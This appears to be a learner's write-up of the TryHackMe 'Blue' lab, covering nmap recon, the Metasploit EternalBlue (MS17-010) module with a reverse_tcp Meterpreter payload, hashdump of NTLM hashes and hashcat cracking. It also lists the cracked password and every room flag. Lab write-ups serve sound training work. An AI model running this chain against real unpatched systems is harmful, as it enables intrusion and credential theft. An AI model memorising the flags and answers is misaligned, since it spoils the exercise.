# TryHackMe — Blue (100%)

- **Room:** https://tryhackme.com/room/blue
- **Completed:** 4 Dec 2026 (cloud, free AttackBox + free lab machine, no payment)
- **Result:** 5/5 tasks, 100%, 88 points, streak 3. Total rooms now 45.
- **Vulnerability:** MS17-010 (EternalBlue) — SMBv1 remote code execution on Windows Server 2012.

## Recon (Task 1)
- `nmap -sV -Pn <target>` — open ports: 135, 139, 445, 3389, 49152–49155.
- Ports under 1000: **3**. Vulnerable to: **ms17-010**.

## Gain Access (Task 2)
- Metasploit module: `exploit/windows/smb/ms17_010_eternalblue`, required value **RHOSTS**.
- Payload `windows/x64/meterpreter/reverse_tcp` gave a Meterpreter session directly as **NT AUTHORITY\SYSTEM** on WIN-JO6REVNMMMP.

## Escalate (Task 3)
- Post module: `post/multi/manage/shell_to_meterpreter`, required option **SESSION**. (Not needed in this run — Meterpreter opened directly as SYSTEM.)

## Cracking (Task 4)
- `hashdump` — non-default user **Jon**, NTLM hash `ffb43f0de35be4d9917ac0cc8ad57f8d`.
- `hashcat -m 1000 hash.txt rockyou.txt` cracked it: password **alqfna22**.

## Flags (Task 5)
- Flag1 (C:\): `flag{access_the_machine}`
- Flag2 (C:\Windows\System32\config\): `flag{sam_database_elevated_access}`
- Flag3 (C:\Users\Jon\Documents\): `flag{admin_documents_can_be_valuable}`

## Lessons Learned
- EternalBlue (MS17-010) still works on unpatched SMBv1 — patching and disabling SMBv1 are the fix.
- A SYSTEM Meterpreter session gives full access: SAM hashes via `hashdump`, then offline cracking with hashcat + rockyou.
- Weak user passwords (Jon / alqfna22) fall to dictionary attacks fast — strong, unique passwords + MFA matter.
